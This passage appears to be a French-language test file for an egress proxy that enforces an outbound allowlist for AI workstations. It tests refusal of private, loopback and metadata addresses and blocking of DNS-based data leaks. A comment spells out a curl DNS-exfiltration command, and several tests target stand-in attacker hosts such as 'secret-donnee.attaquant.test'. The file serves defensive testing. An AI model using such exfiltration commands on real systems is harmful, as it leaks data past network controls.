// SPDX-License-Identifier: EUPL-1.2
// Copyright (c) 2026 WeValue Consulting

import { afterEach, describe, expect, test } from "bun:test";
import { existsSync, readdirSync, readFileSync, readlinkSync } from "node:fs";
import {
  createServer as createHttpServer,
  type IncomingMessage,
  type Server,
} from "node:http";
import { connect, createServer, type Socket } from "node:net";
import { join } from "node:path";
import { publicInternetRanges } from "../../shared/internet-public";
import {
  type EgressPolicy,
  type EgressRule,
  egressDecision,
  egressFor,
  isHostName,
  refusalBeforeResolution,
  setEgressPolicy,
  setEgressResolver,
  startEgressFilter,
  stopEgressFilter,
  upstreamFor,
} from "../src/egress";
import {
  ceQuiEstAdmis,
  demarrerSortie,
  gardeDesAdresses,
  lireSortieHotes,
  portDeSortie,
  regleDeSortie,
  routesDeSortie,
} from "../src/sortie";

/**
 * Escouade (#550) : le mandataire de sortie des ordinateurs, et le chemin du poste vers lui. Le banc
 * Docker (`tests/sortie-reseau.docker.test.ts`) éprouve le réseau lui-même ; ici, ce que le code décide.
 */

function admis(raw: string) {
  const lu = lireSortieHotes(raw);
  if (!lu.ok) throw new Error(lu.erreur);
  return lu;
}

describe("SORTIE_HOTES, la liste de l'exploitant", () => {
  test("absente ou vide, elle n'admet rien", () => {
    for (const raw of [undefined, "", "  ,  "]) {
      const lu = lireSortieHotes(raw);
      expect(lu.ok && lu.policy).toEqual({
        mode: "allowlist_only",
        rules: [],
      });
      expect(
        lu.ok && egressDecision(lu.policy, "example.com", 443).allowed,
      ).toBe(false);
    }
  });

  test("elle se lit comme les règles de l'écran Réseau, séparée par des virgules ou des espaces", () => {
    expect(
      admis(
        "albert.api.etalab.gouv.fr, *.gouv.fr site.fr:443\nmcp-interne:8000-8100 10.0.0.0/8 192.0.2.7:5432 [2001:db8::1]:443 2001:db8::/32",
      ).policy.rules,
    ).toEqual([
      { type: "domain", value: "albert.api.etalab.gouv.fr" },
      { type: "domain", value: "*.gouv.fr" },
      { type: "domain", value: "site.fr", ports: "443" },
      { type: "domain", value: "mcp-interne", ports: "8000-8100" },
      { type: "cidr", value: "10.0.0.0/8" },
      { type: "cidr", value: "192.0.2.7", ports: "5432" },
      { type: "cidr", value: "2001:db8::1", ports: "443" },
      { type: "cidr", value: "2001:db8::/32" },
    ]);
  });

  test("une entrée qui ne se lit pas refuse le démarrage, et l'erreur la nomme", () => {
    for (const [entree, nommee] of [
      ["https://site.fr", "https://site.fr"],
      ["site.fr:0", "site.fr:0"],
      ["site.fr:99999", "site.fr:99999"],
      // La virgule sépare deux entrées : le second port, seul, n'est pas un hôte.
      ["site.fr:443,8443", "8443"],
      ["site.fr:9-1", "site.fr:9-1"],
      ["sous_tiret.fr", "sous_tiret.fr"],
      ["10.0.0.0/33", "10.0.0.0/33"],
      ["10.0.0", "10.0.0"],
    ]) {
      const lu = lireSortieHotes(`albert.api.etalab.gouv.fr ${entree}`);
      expect({ entree, ok: lu.ok }).toEqual({ entree, ok: false });
      expect(!lu.ok && lu.erreur).toStartWith(`« ${nommee} » ne se lit pas`);
    }
    expect(regleDeSortie("site.fr")).toEqual({
      type: "domain",
      value: "site.fr",
    });
  });

  test("un hôte nommé est admis, avec les noms en dessous ; un autre est refusé", () => {
    const { policy } = admis("albert.api.etalab.gouv.fr, site.fr:443");
    expect(
      egressDecision(policy, "albert.api.etalab.gouv.fr", 443).allowed,
    ).toBe(true);
    expect(
      egressDecision(policy, "x.albert.api.etalab.gouv.fr", 443).allowed,
    ).toBe(true);
    expect(egressDecision(policy, "site.fr", 443).allowed).toBe(true);
    expect(egressDecision(policy, "site.fr", 22).allowed).toBe(false);
    expect(egressDecision(policy, "exemple.com", 443).allowed).toBe(false);
    // `*.` : les noms en dessous seulement.
    const dessous = admis("*.gouv.fr").policy;
    expect(egressDecision(dessous, "albert.gouv.fr", 443).allowed).toBe(true);
    expect(egressDecision(dessous, "gouv.fr", 443).allowed).toBe(false);
    // Le refus de toujours tient même pour un nom admis.
    expect(egressDecision(policy, "169.254.169.254", 80).allowed).toBe(false);
  });

  /**
   * Escouade (#959) : la ligne d'exemple du profil souverain est la liste d'exemple du guide de
   * l'administrateur, dans le même ordre. Elle se lit, et elle admet le nouveau domaine de Service
   * Public, vers lequel l'ancien redirige : avec l'ancien seul, un exploitant qui la décommentait
   * fermait `www.service-public.gouv.fr` au mandataire de sortie.
   */
  test("la ligne d'exemple du profil souverain est la liste d'exemple du guide, et admet le nouveau domaine de Service Public (#959)", () => {
    const racine = join(import.meta.dir, "..", "..");
    const profil = readFileSync(join(racine, ".env.souverain.example"), "utf8");
    const exemple = profil.match(/^# SORTIE_HOTES=(.+)$/m)?.[1] ?? "";
    const guide = readFileSync(
      join(racine, "docs", "guide", "administrateurs.md"),
      "utf8",
    );
    const bloc =
      guide.match(
        /\*\*Une liste d'exemple\.\*\*[\s\S]*?```text\n([\s\S]*?)```/,
      )?.[1] ?? "";
    const domaines = (texte: string) =>
      texte.split(/[\s,]+/).filter((domaine) => domaine !== "");
    expect(domaines(bloc)).toContain("service-public.gouv.fr");
    expect(domaines(exemple)).toEqual(domaines(bloc));
    const { policy } = admis(exemple);
    for (const hote of [
      "service-public.gouv.fr",
      "www.service-public.gouv.fr",
      "www.service-public.fr",
      "www.legifrance.gouv.fr",
    ])
      expect({
        hote,
        admis: egressDecision(policy, hote, 443).allowed,
      }).toEqual({ hote, admis: true });
  });

  test("* admet l'internet public, jamais une adresse privée ou réservée, sauf écrite", () => {
    const { policy, toutPublic } = admis("* mcp-interne");
    expect(toutPublic).toBe(true);
    expect(
      egressDecision(policy, "site.fr", 443, ["93.184.215.14"]).allowed,
    ).toBe(true);
    // Un nom qui se résout vers une adresse privée (172.18.0.4.nip.io, *DNS rebinding*) est refusé.
    expect(
      egressDecision(policy, "172.18.0.4.nip.io", 443, ["172.18.0.4"]).allowed,
    ).toBe(false);
    expect(egressDecision(policy, "10.0.0.5", 5432).allowed).toBe(false);
    // Un service interne nommé passe la politique par son nom, mais la garde des adresses le refuse
    // tant que son adresse n'est pas écrite.
    expect(
      egressDecision(policy, "mcp-interne", 8080, ["172.18.0.9"]).allowed,
    ).toBe(true);
    const connexion = {
      host: "mcp-interne",
      port: 8080,
      addresses: ["172.18.0.9"],
    };
    expect(gardeDesAdresses(admis("* mcp-interne"))(connexion)).toContain(
      "mcp-interne se résout en 172.18.0.9",
    );
    expect(
      gardeDesAdresses(admis("mcp-interne 172.18.0.9"))(connexion),
    ).toBeNull();
    expect(
      gardeDesAdresses(admis("mcp-interne 172.18.0.0/16:8080"))(connexion),
    ).toBeNull();
    expect(
      gardeDesAdresses(admis("mcp-interne 172.18.0.0/16:9090"))(connexion),
    ).not.toBeNull();
    // L'internet public passe sans rien écrire, sous toutes les écritures d'une adresse privée non.
    expect(
      gardeDesAdresses(admis("site.fr"))({
        host: "site.fr",
        port: 443,
        addresses: ["93.184.215.14"],
      }),
    ).toBeNull();
    for (const adresse of ["::ffff:127.0.0.1", "64:ff9b::7f00:1", "fd00::1"])
      expect({
        adresse,
        refus:
          gardeDesAdresses(admis("site.fr"))({
            host: "site.fr",
            port: 443,
            addresses: [adresse],
          }) !== null,
      }).toEqual({ adresse, refus: true });
  });

  test("le journal dit ce qui est admis, ou que rien ne l'est", () => {
    expect(ceQuiEstAdmis(admis(""))).toContain("SORTIE_HOTES est vide");
    expect(ceQuiEstAdmis(admis("site.fr *"))).toBe(
      "site.fr, * (tout l'internet public, sans adresse privée)",
    );
  });

  test("SORTIE_PORT vaut 3128 par défaut, et un port illisible est refusé", () => {
    expect(portDeSortie(undefined)).toBe(3128);
    expect(portDeSortie(" 8080 ")).toBe(8080);
    expect(portDeSortie("0")).toBeNull();
    expect(portDeSortie("http")).toBeNull();
  });
});

/** Les réponses d'une route du mandataire, sans réseau. */
async function route(
  routes: ReturnType<typeof routesDeSortie>,
  url: string,
): Promise<{ answered: boolean; status?: number; body?: string }> {
  let status: number | undefined;
  let body = "";
  const response = {
    writeHead(code: number) {
      status = code;
      return this;
    },
    end(text?: string) {
      body = text ?? "";
      return this;
    },
  };
  const answered = await routes(
    { url, method: "GET" } as IncomingMessage,
    response as never,
  );
  return { answered, ...(status === undefined ? {} : { status }), body };
}

describe("la résolution des noms pour les ordinateurs", () => {
  test("un nom nommé est résolu ; un autre n'est pas même demandé au DNS, et le refus est écrit", async () => {
    const demandes: string[] = [];
    const journal: string[] = [];
    const routes = routesDeSortie(admis("dehors.test"), {
      resoudre: async (nom) => {
        demandes.push(nom);
        return ["192.0.2.10"];
      },
      journal: (ligne) => journal.push(ligne),
    });
    expect(await route(routes, "/resoudre?nom=Dehors.Test.")).toEqual({
      answered: true,
      status: 200,
      body: JSON.stringify({ nom: "dehors.test", adresses: ["192.0.2.10"] }),
    });
    const refus = await route(routes, "/resoudre?nom=secret.attaquant.test");
    expect(refus.status).toBe(404);
    expect(refus.body).toContain("SORTIE_HOTES");
    expect(demandes).toEqual(["dehors.test"]);
    expect(journal).toEqual([
      "sortie : résolution refusée pour secret.attaquant.test, absent de SORTIE_HOTES.",
    ]);
  });

  test("sous *, tout nom est résolu ; une adresse ou un nom vide n'est pas une question", async () => {
    const routes = routesDeSortie(admis("*"), {
      resoudre: async () => ["93.184.215.14"],
      journal: () => undefined,
    });
    expect((await route(routes, "/resoudre?nom=site.fr")).status).toBe(200);
    expect((await route(routes, "/resoudre?nom=10.0.0.1")).status).toBe(400);
    expect((await route(routes, "/resoudre?nom=")).status).toBe(400);
  });

  test("un nom qui ne se résout pas rend 404 ; la santé répond ; le reste n'est pas une route", async () => {
    const routes = routesDeSortie(admis("dehors.test"), {
      resoudre: async () => {
        throw new Error("NXDOMAIN");
      },
      journal: () => undefined,
    });
    expect((await route(routes, "/resoudre?nom=dehors.test")).status).toBe(404);
    expect(await route(routes, "/sante")).toEqual({
      answered: true,
      status: 200,
      body: "ok",
    });
    expect((await route(routes, "/ailleurs")).answered).toBe(false);
  });
});

describe("le poste derrière le mandataire", () => {
  test("SORTIE_URL l'emporte sur les proxys de sortie ; vide, elle ne compte pas", () => {
    expect(
      upstreamFor("veille", {
        SORTIE_URL: "http://sortie:3128",
        EGRESS_PROXY_VEILLE: "http://proxy-veille:8080",
        EGRESS_PROXY_DEFAULT: "http://proxy:8080",
      }),
    ).toEqual({ server: "http://sortie:3128" });
    expect(
      upstreamFor("veille", {
        SORTIE_URL: "  ",
        EGRESS_PROXY_DEFAULT: "http://proxy:8080",
      }),
    ).toEqual({ server: "http://proxy:8080" });
  });
});

const servers: Server[] = [];
afterEach(async () => {
  await stopEgressFilter();
  setEgressResolver(null);
  await Promise.all(
    servers
      .splice(0)
      .map((server) => new Promise((done) => server.close(() => done(null)))),
  );
});

/** Un CONNECT au port sans identifiants, au nom d'un collègue IA s'il est nommé. */
function connectThrough(
  port: number,
  target: string,
  botId?: string,
): Promise<string> {
  const secret = botId ? (egressFor(botId, {})?.password ?? "") : "";
  return new Promise((resolve, reject) => {
    const socket: Socket = connect(port, "127.0.0.1", () => {
      socket.write(
        `CONNECT ${target} HTTP/1.1\r\nHost: ${target}\r\n${botId ? `Proxy-Authorization: Basic ${Buffer.from(`${botId}:${secret}`).toString("base64")}\r\n` : ""}\r\n`,
      );
    });
    let seen = "";
    socket.setTimeout(5_000, () => socket.destroy(new Error("timed out")));
    socket.on("data", (chunk) => {
      seen += chunk.toString();
      if (seen.includes("\r\n\r\n") && seen.startsWith("HTTP/1.1 200")) {
        socket.destroy();
        resolve(seen);
      }
    });
    socket.on("end", () => resolve(seen));
    socket.on("error", reject);
  });
}

/** Un serveur TCP sur la boucle locale, qui accepte et referme : « dehors ». */
async function dehors(): Promise<number> {
  const server = createServer((socket) => {
    socket.on("error", () => undefined);
    socket.end();
  });
  servers.push(server as unknown as Server);
  await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
  return (server.address() as { port: number }).port;
}

describe("le mandataire, de bout en bout sur la boucle locale", () => {
  test("il joint un hôte nommé, refuse un hôte non nommé et l'écrit à son journal", async () => {
    const port = await dehors();
    setEgressResolver(async (host) =>
      host === "dehors.test"
        ? ["127.0.0.1"]
        : host === "ailleurs.test"
          ? ["127.0.0.2"]
          : [],
    );
    const journal: string[] = [];
    // « dehors » est sur la boucle locale : son adresse est écrite, sans quoi la garde la refuse.
    const demarre = await demarrerSortie(
      { SORTIE_HOTES: "dehors.test 127.0.0.1", SORTIE_ECOUTE: "127.0.0.1" },
      { journal: (ligne) => journal.push(ligne), port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    expect(journal[0]).toContain("Admis : dehors.test");

    expect(
      await connectThrough(demarre.port, `dehors.test:${port}`),
    ).toStartWith("HTTP/1.1 200");
    const refus = await connectThrough(demarre.port, `ailleurs.test:${port}`);
    expect(refus).toStartWith("HTTP/1.1 403");
    expect(journal.at(-1)).toBe(
      `sortie : connexion refusée vers ailleurs.test:${port}. ailleurs.test:${port} is not on this deployment's network allowlist. Pour l'ouvrir, l'exploitant l'ajoute à SORTIE_HOTES.`,
    );
  });

  test("un nom admis qui se résout en adresse privée ou de bouclage est refusé, sauf adresse écrite dans la liste", async () => {
    const port = await dehors();
    let reponse = ["127.0.0.1"];
    setEgressResolver(async (host) => (host === "site.test" ? reponse : []));
    const journal: string[] = [];
    const demarre = await demarrerSortie(
      { SORTIE_HOTES: "site.test", SORTIE_ECOUTE: "127.0.0.1" },
      { journal: (ligne) => journal.push(ligne), port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    // Vers la boucle locale : un service de la machine du mandataire.
    expect(await connectThrough(demarre.port, `site.test:${port}`)).toStartWith(
      "HTTP/1.1 403",
    );
    expect(journal.at(-1)).toBe(
      `sortie : connexion refusée vers site.test:${port}. site.test se résout en 127.0.0.1, une adresse privée ou réservée : un nom de SORTIE_HOTES ne mène qu'à l'internet public, ou à une adresse ou une plage que la liste écrit. Le nom est déjà admis : pour ouvrir ce service, l'exploitant écrit aussi son adresse dans SORTIE_HOTES, seule et avec son port (172.20.0.5:8000), plutôt qu'une plage, qu'il ouvrirait en entier à tous les ordinateurs.`,
    );
    // Vers une adresse privée, celle d'un service de la composition par exemple.
    reponse = ["10.20.30.40"];
    expect(await connectThrough(demarre.port, "site.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    // Une seule adresse privée parmi des publiques suffit (*DNS rebinding*).
    reponse = ["93.184.215.14", "172.18.0.4"];
    expect(await connectThrough(demarre.port, "site.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    // En clair aussi : une requête au proxy, par une socket, sans `fetch` (la garde des tests refuse
    // un nom qui n'est pas local, même par un proxy).
    reponse = ["127.0.0.1"];
    const enClair = await new Promise<string>((resolve, reject) => {
      const socket = connect(demarre.port, "127.0.0.1", () =>
        socket.write(
          `GET http://site.test:${port}/ HTTP/1.1\r\nHost: site.test:${port}\r\nConnection: close\r\n\r\n`,
        ),
      );
      let vu = "";
      socket.on("data", (chunk) => {
        vu += chunk.toString();
      });
      socket.on("end", () => resolve(vu));
      socket.on("error", reject);
    });
    expect(enClair).toStartWith("HTTP/1.1 403");
    await stopEgressFilter();

    // Écrite en toutes lettres dans la liste, l'adresse privée passe, sur ses ports.
    reponse = ["127.0.0.1"];
    const ecrite = await demarrerSortie(
      {
        SORTIE_HOTES: `site.test 127.0.0.1:${port}`,
        SORTIE_ECOUTE: "127.0.0.1",
      },
      { journal: () => undefined, port: 0 },
    );
    if (!ecrite.ok) throw new Error(ecrite.erreur);
    expect(await connectThrough(ecrite.port, `site.test:${port}`)).toStartWith(
      "HTTP/1.1 200",
    );
    expect(await connectThrough(ecrite.port, "site.test:22")).toStartWith(
      "HTTP/1.1 403",
    );
    // Jointe par son adresse en chiffres, l'adresse écrite passe aussi : `decide` ne lui donne pas
    // d'adresses résolues, et la garde des résolutions vides ne vaut que pour un nom.
    expect(await connectThrough(ecrite.port, `127.0.0.1:${port}`)).toStartWith(
      "HTTP/1.1 200",
    );
  });

  test("un nom admis dont la résolution est vide est refusé, au lieu d'être joint par son nom", async () => {
    setEgressResolver(async () => []);
    const journal: string[] = [];
    const demarre = await demarrerSortie(
      { SORTIE_HOTES: "localhost vide.test", SORTIE_ECOUTE: "127.0.0.1" },
      { journal: (ligne) => journal.push(ligne), port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    // Sans adresse vérifiée, le mandataire se connecterait par le nom, après une seconde résolution
    // que la garde ne verrait pas : `localhost` mènerait à la boucle locale.
    for (const nom of ["localhost", "vide.test"]) {
      const refus = await connectThrough(demarre.port, `${nom}:443`);
      expect({ nom, refus: refus.split("\r\n")[0] }).toEqual({
        nom,
        refus: "HTTP/1.1 403 Forbidden",
      });
      expect(refus).toContain(`${nom} could not be resolved.`);
    }
    expect(journal.at(-1)).toStartWith(
      "sortie : connexion refusée vers vide.test:443. vide.test could not be resolved.",
    );
  });

  test("le SearXNG du déploiement est refusé par son nom et par son adresse, même nommé ou dans une plage nommée", async () => {
    const port = await dehors();
    setEgressResolver(async (host) =>
      host === "dehors.test"
        ? ["127.0.0.1"]
        : host === "searxng.test"
          ? ["127.0.0.2"]
          : [],
    );
    const journal: string[] = [];
    const demarre = await demarrerSortie(
      {
        SORTIE_HOTES: "dehors.test searxng.test 127.0.0.0/8",
        SORTIE_ECOUTE: "127.0.0.1",
        SEARXNG_URL: "http://SearXNG.test.:8080",
      },
      { journal: (ligne) => journal.push(ligne), port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    expect(journal[0]).toContain(
      "Refusé en toute circonstance : searxng.test (SEARXNG_URL).",
    );
    expect(
      await connectThrough(demarre.port, `dehors.test:${port}`),
    ).toStartWith("HTTP/1.1 200");
    expect(await connectThrough(demarre.port, "searxng.test:8080")).toStartWith(
      "HTTP/1.1 403",
    );
    // Par son adresse, que la plage nommée couvre : refusé aussi.
    expect(await connectThrough(demarre.port, "127.0.0.2:8080")).toStartWith(
      "HTTP/1.1 403",
    );
  });

  test("une liste illisible ne démarre rien", async () => {
    const demarre = await demarrerSortie({ SORTIE_HOTES: "https://site.fr" });
    expect(demarre.ok).toBe(false);
  });
});

describe("le filtre du poste résout par le mandataire", () => {
  /**
   * Un mandataire factice : il résout `dehors.test` seul, et accepte tout CONNECT. Sous une règle de
   * plage (« tout autoriser » d'un collègue IA, #112), le poste doit résoudre le nom : sur le réseau
   * interne, seul le mandataire le peut.
   */
  async function faux(
    reponses: Record<string, string[]> = { "dehors.test": ["127.0.0.1"] },
  ): Promise<{
    url: string;
    resolus: string[];
    tunnels: string[];
  }> {
    const resolus: string[] = [];
    const tunnels: string[] = [];
    const server = createHttpServer((request, response) => {
      const url = new URL(request.url ?? "/", "http://x.invalid");
      const nom = url.searchParams.get("nom") ?? "";
      resolus.push(nom);
      const adresses = reponses[nom];
      if (url.pathname === "/resoudre" && adresses) {
        response.writeHead(200, { "content-type": "application/json" });
        response.end(JSON.stringify({ nom, adresses }));
        return;
      }
      response.writeHead(404).end("{}");
    });
    server.on("connect", (request: IncomingMessage, socket: Socket) => {
      tunnels.push(request.url ?? "");
      socket.end("HTTP/1.1 200 Connection Established\r\n\r\n");
    });
    servers.push(server);
    await new Promise<void>((done) => server.listen(0, "127.0.0.1", done));
    const { port } = server.address() as { port: number };
    return { url: `http://127.0.0.1:${port}`, resolus, tunnels };
  }

  test("un nom nommé passe, résolu par le mandataire ; un autre est refusé comme un nom qui ne se résout pas", async () => {
    const sortie = await faux();
    const filter = await startEgressFilter({ env: { SORTIE_URL: sortie.url } });
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [{ type: "cidr", value: "127.0.0.0/8" }],
    });
    expect(
      await connectThrough(filter.port, "dehors.test:443", "veille"),
    ).toStartWith("HTTP/1.1 200");
    const refus = await connectThrough(
      filter.port,
      "ailleurs.test:443",
      "veille",
    );
    expect(refus).toContain("ailleurs.test could not be resolved.");
    expect(sortie.resolus).toEqual(["dehors.test", "ailleurs.test"]);
    // Le tunnel part au mandataire, par le nom : c'est lui qui se connecte.
    expect(sortie.tunnels).toEqual(["dehors.test:443"]);
  });

  test("sous « tout autoriser » de l'écran (#112), un hôte public passe par le mandataire ; un nom qu'il résout en adresse privée est refusé", async () => {
    const sortie = await faux({
      "dehors.test": ["93.184.215.14"],
      "prive.test": ["172.18.0.4"],
    });
    const filter = await startEgressFilter({ env: { SORTIE_URL: sortie.url } });
    // La politique que le serveur pousse à un collègue IA sous « tout autoriser » (`botEgressPolicy`).
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: publicInternetRanges().map(
        (value): EgressRule => ({ type: "cidr", value }),
      ),
    });
    expect(
      await connectThrough(filter.port, "dehors.test:443", "veille"),
    ).toStartWith("HTTP/1.1 200");
    expect(
      await connectThrough(filter.port, "prive.test:443", "veille"),
    ).toStartWith("HTTP/1.1 403");
    expect(sortie.resolus).toEqual(["dehors.test", "prive.test"]);
    expect(sortie.tunnels).toEqual(["dehors.test:443"]);
  });

  test("un service refusé (#112) que le mandataire ne résout pas reste refusé par son nom, et le reste passe", async () => {
    const sortie = await faux();
    const filter = await startEgressFilter({ env: { SORTIE_URL: sortie.url } });
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [
        { type: "domain", value: "dehors.test" },
        { type: "domain", value: "searxng.test" },
      ],
      refusedServices: ["searxng.test"],
    });
    expect(
      await connectThrough(filter.port, "dehors.test:443", "veille"),
    ).toStartWith("HTTP/1.1 200");
    expect(
      await connectThrough(filter.port, "searxng.test:8080", "veille"),
    ).toStartWith("HTTP/1.1 403");
    expect(sortie.tunnels).toEqual(["dehors.test:443"]);
  });

  test("le mandataire enchaîne vers le proxy de l'administration (EGRESS_PROXY_DEFAULT, egress.env)", async () => {
    // Ici, le faux tient lieu du proxy de l'administration, en amont du mandataire.
    const amont = await faux();
    const demarre = await demarrerSortie(
      {
        SORTIE_HOTES: "dehors.test",
        SORTIE_ECOUTE: "127.0.0.1",
        EGRESS_PROXY_DEFAULT: amont.url,
      },
      { journal: () => undefined, port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    expect(await connectThrough(demarre.port, "dehors.test:443")).toStartWith(
      "HTTP/1.1 200",
    );
    expect(await connectThrough(demarre.port, "ailleurs.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    expect(amont.tunnels).toEqual(["dehors.test:443"]);
  });

  test("sans SORTIE_URL, le poste ne demande rien au mandataire", async () => {
    const sortie = await faux();
    const filter = await startEgressFilter({ env: {} });
    setEgressResolver(async () => ["127.0.0.1"]);
    setEgressPolicy("veille", {
      mode: "allowlist_only",
      rules: [{ type: "cidr", value: "127.0.0.0/8" }],
    });
    await connectThrough(filter.port, "dehors.test:9", "veille");
    expect(sortie.resolus).toEqual([]);
    expect(sortie.tunnels).toEqual([]);
  });
});

/** Le résolveur noté : chaque nom demandé, dans l'ordre, et ce qu'il répond. */
function resolveurNote(reponses: Record<string, string[]>): string[] {
  const demandes: string[] = [];
  setEgressResolver(async (nom) => {
    demandes.push(nom);
    return reponses[nom] ?? [];
  });
  return demandes;
}

/** Un proxy amont factice, qui accepte tout CONNECT : les tunnels qu'il a ouverts. */
async function amontFactice(): Promise<{ url: string; tunnels: string[] }> {
  const tunnels: string[] = [];
  const amont = createHttpServer((_request, response) =>
    response.writeHead(404).end(),
  );
  amont.on("connect", (request: IncomingMessage, socket: Socket) => {
    tunnels.push(request.url ?? "");
    socket.end("HTTP/1.1 200 Connection Established\r\n\r\n");
  });
  servers.push(amont);
  await new Promise<void>((done) => amont.listen(0, "127.0.0.1", done));
  const { port } = amont.address() as { port: number };
  return { url: `http://127.0.0.1:${port}`, tunnels };
}

/**
 * Escouade (#982) : le mandataire juge un nom avant de le résoudre. Un nom que `SORTIE_HOTES` refuse
 * quelles que soient ses adresses ne part pas au résolveur, sur aucune voie : sinon une commande du
 * terminal (`curl -x http://sortie:3128 https://<donnée>.<domaine de l'attaquant>`) ferait sortir une
 * donnée par le DNS, quelle que soit la liste. Le résolveur est noté (`setEgressResolver`) : la garde
 * des tests refuse de toute façon une vraie requête DNS.
 */
describe("aucun nom refusé ne part au DNS (#982)", () => {
  /** Une requête HTTP en adresse absolue au mandataire, par une socket : sa réponse brute. */
  function enClair(port: number, url: string): Promise<string> {
    const { host } = new URL(url);
    return new Promise((resolve, reject) => {
      const socket = connect(port, "127.0.0.1", () =>
        socket.write(
          `GET ${url} HTTP/1.1\r\nHost: ${host}\r\nConnection: close\r\n\r\n`,
        ),
      );
      let vu = "";
      socket.setTimeout(5_000, () => socket.destroy(new Error("timed out")));
      socket.on("data", (chunk) => {
        vu += chunk.toString();
      });
      socket.on("end", () => resolve(vu));
      socket.on("error", reject);
    });
  }

  async function mandataire(
    env: Record<string, string>,
    options: {
      journal?: (ligne: string) => void;
      resoudre?: (nom: string) => Promise<string[]>;
    } = {},
  ): Promise<number> {
    const demarre = await demarrerSortie(
      { SORTIE_ECOUTE: "127.0.0.1", ...env },
      { journal: () => undefined, ...options, port: 0 },
    );
    if (!demarre.ok) throw new Error(demarre.erreur);
    return demarre.port;
  }

  test("CONNECT vers un nom absent de SORTIE_HOTES : refusé, et le nom n'est pas demandé au résolveur", async () => {
    const port = await dehors();
    const demandes = resolveurNote({ "dehors.test": ["127.0.0.1"] });
    const journal: string[] = [];
    const sortie = await mandataire(
      { SORTIE_HOTES: `dehors.test 127.0.0.1:${port}` },
      { journal: (ligne) => journal.push(ligne) },
    );
    const refus = await connectThrough(
      sortie,
      "secret-donnee.attaquant.test:443",
    );
    expect(refus).toStartWith("HTTP/1.1 403");
    expect(journal.at(-1)).toBe(
      "sortie : connexion refusée vers secret-donnee.attaquant.test:443. secret-donnee.attaquant.test:443 is not on this deployment's network allowlist. Pour l'ouvrir, l'exploitant l'ajoute à SORTIE_HOTES.",
    );
    expect(demandes).toEqual([]);
    // Le nom admis est résolu, puis joint à l'adresse vérifiée, comme avant.
    expect(await connectThrough(sortie, `dehors.test:${port}`)).toStartWith(
      "HTTP/1.1 200",
    );
    expect(demandes).toEqual(["dehors.test"]);
  });

  test("HTTP en adresse absolue vers un nom absent : refusé, sans résolution", async () => {
    const demandes = resolveurNote({});
    const journal: string[] = [];
    const sortie = await mandataire(
      { SORTIE_HOTES: "dehors.test" },
      { journal: (ligne) => journal.push(ligne) },
    );
    const refus = await enClair(
      sortie,
      "http://secret-donnee.attaquant.test/fuite?donnee=1",
    );
    expect(refus).toStartWith("HTTP/1.1 403");
    expect(refus).toContain(
      "secret-donnee.attaquant.test:80 is not on this deployment's network allowlist.",
    );
    expect(journal.at(-1)).toStartWith(
      "sortie : connexion refusée vers secret-donnee.attaquant.test:80.",
    );
    expect(demandes).toEqual([]);
  });

  test("GET /resoudre d'un nom absent, par le port du mandataire : 404, sans résolution", async () => {
    const demandes = resolveurNote({});
    const resolus: string[] = [];
    const sortie = await mandataire(
      { SORTIE_HOTES: "dehors.test" },
      {
        resoudre: async (nom) => {
          resolus.push(nom);
          return ["192.0.2.10"];
        },
      },
    );
    const reponse = await fetch(
      `http://127.0.0.1:${sortie}/resoudre?nom=secret-donnee.attaquant.test`,
    );
    expect(reponse.status).toBe(404);
    expect(resolus).toEqual([]);
    expect(demandes).toEqual([]);
  });

  test("la garde reste entière : un nom admis est résolu et ses adresses jugées ; une adresse en chiffres est jugée sans résolution", async () => {
    const demandes = resolveurNote({
      "site.test": ["10.20.30.40"],
      "public.test": ["93.184.215.14", "127.0.0.1"],
    });
    const sortie = await mandataire({ SORTIE_HOTES: "site.test public.test" });
    // Admis par son nom, il se résout en adresse privée : refusé après résolution, par la garde.
    const prive = await connectThrough(sortie, "site.test:443");
    expect(prive).toStartWith("HTTP/1.1 403");
    expect(prive).toContain("site.test se résout en 10.20.30.40");
    // Une seule adresse de bouclage parmi des publiques suffit (*DNS rebinding*).
    expect(await connectThrough(sortie, "public.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    // Une adresse en chiffres hors de la liste, celle des métadonnées du nuage : refusées.
    expect(await connectThrough(sortie, "10.20.30.40:443")).toStartWith(
      "HTTP/1.1 403",
    );
    expect(await connectThrough(sortie, "169.254.169.254:80")).toContain(
      "cloud metadata",
    );
    // Une adresse que `isIP` ne lit pas, mais que le résolveur du système lirait (`127.1`,
    // `2130706433`) : un nom qu'aucune entrée n'admet, refusé avant toute résolution.
    for (const cible of ["127.1:443", "2130706433:443"])
      expect(await connectThrough(sortie, cible)).toStartWith("HTTP/1.1 403");
    expect(demandes).toEqual(["site.test", "public.test"]);
  });

  test("la règle ne change pas : une adresse écrite admet un nom qui s'y résout, sur son port seulement, et ce nom-là est résolu pour être jugé", async () => {
    const port = await dehors();
    const demandes = resolveurNote({ "alias.test": ["127.0.0.1"] });
    const sortie = await mandataire({
      SORTIE_HOTES: `dehors.test 127.0.0.1:${port}`,
    });
    // Sur le port de l'adresse écrite, un nom absent de la liste peut s'y résoudre : résolu, puis admis.
    expect(await connectThrough(sortie, `alias.test:${port}`)).toStartWith(
      "HTTP/1.1 200",
    );
    // Sur un autre port, rien ne peut l'admettre : refusé sans résolution.
    expect(await connectThrough(sortie, "alias.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    expect(demandes).toEqual(["alias.test"]);
  });

  test("sous *, un nom est résolu pour être jugé, comme /resoudre le fait ; une adresse privée reste refusée", async () => {
    const demandes = resolveurNote({ "prive.test": ["10.0.0.5"] });
    const sortie = await mandataire({ SORTIE_HOTES: "*" });
    expect(await connectThrough(sortie, "prive.test:443")).toStartWith(
      "HTTP/1.1 403",
    );
    expect(demandes).toEqual(["prive.test"]);
  });

  test("le SearXNG du déploiement est refusé par son nom sans résolution, même sous une plage qui couvre son port", async () => {
    const demandes = resolveurNote({ "searxng.test": ["127.0.0.2"] });
    const sortie = await mandataire({
